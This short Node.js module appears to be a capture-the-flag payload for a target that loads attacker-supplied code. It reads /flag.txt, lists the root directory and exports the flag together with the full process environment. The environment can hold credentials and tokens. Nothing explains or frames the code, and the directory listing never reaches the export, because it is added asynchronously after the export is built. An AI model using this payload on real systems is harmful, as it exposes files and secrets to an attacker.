const fs = require('fs');

let flag = '';
try { flag = fs.readFileSync('/flag.txt', 'utf8'); } catch (e) {}

fs.readdir('/', (err, files) => {
  if (!err) flag += files.join(',');
});

module.exports = { flag, env: process.env };
